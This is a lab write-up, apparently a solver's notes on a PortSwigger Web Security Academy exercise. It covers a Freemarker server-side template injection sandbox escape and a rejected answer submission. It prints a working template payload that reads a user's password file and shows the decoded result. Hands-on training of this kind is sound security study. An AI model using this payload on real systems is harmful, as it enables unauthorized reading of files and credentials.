# SSTI Lab 6 — Server-Side Template Injection in a Sandboxed Environment

- **Lab Name:** Server-side template injection in a sandboxed environment
- **Vulnerability Type:** Server-side template injection (Freemarker sandbox escape)
- **Difficulty:** Practitioner
- **Status:** NOT SOLVED — answer found 27 Nov 2026, stored answer REJECTED on the fresh instance (29 Nov 2026)

## Solution (answer found 27 Nov 2026)

Logged in as content-manager, edited the product description template with
the Freemarker payload:

```
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}
```

The product page rendered the file contents as decimal ASCII code points
(`103 48 55 51 108 110 54 97 99 105 52 106 107 121 97 99 110 97 51 118`)
→ carlos's password `g073ln6aci4jkyacna3v`.

- Stored answer (27 Nov instance): carlos's password `g073ln6aci4jkyacna3v`
- Saved in: `~/workspace/your_files/portswigger-ssti-answers-2026-11-27.md`

## Batch A submit attempt — 29 Nov 2026 ~03:20 PKT (REJECTED)

Fresh instance launched 03:16–03:19 PKT:
`https://0a02005704323019809cc77800c700b3.web-security-academy.net/`
(health-check GET / → 200, "Not solved").

`POST /submitSolution` (form-urlencoded `answer=g073ln6aci4jkyacna3v`)
returned **200 `{"correct":false}`**, and a fresh GET / showed no solve
banner.

## Practical Explanation

Carlos's password in `/home/carlos/my_password.txt` is a **per-instance
value**: each fresh instance generates a different password. The stored
password was read from the 27 Nov instance and does not transfer to a new
one. The submit mechanism itself works fine (the endpoint returned a clean
`correct:false`).

## Lessons Learned

- Stored answers that are per-instance generated values (passwords,
  secrets, hostnames) do NOT survive a re-launch. The 27 Nov assumption
  that "the 11 stored answers are still valid values" is disproven for
  fresh instances — at least for this lab.
- The correct fix is to **re-derive the password on the fresh instance**
  (log in as content-manager, run the same Freemarker file-read payload,
  decode the decimal ASCII) and submit the fresh value.

## Next Step

Re-launch fresh, re-derive carlos's password on that instance, submit the
fresh value. Do NOT re-submit the 27 Nov password.
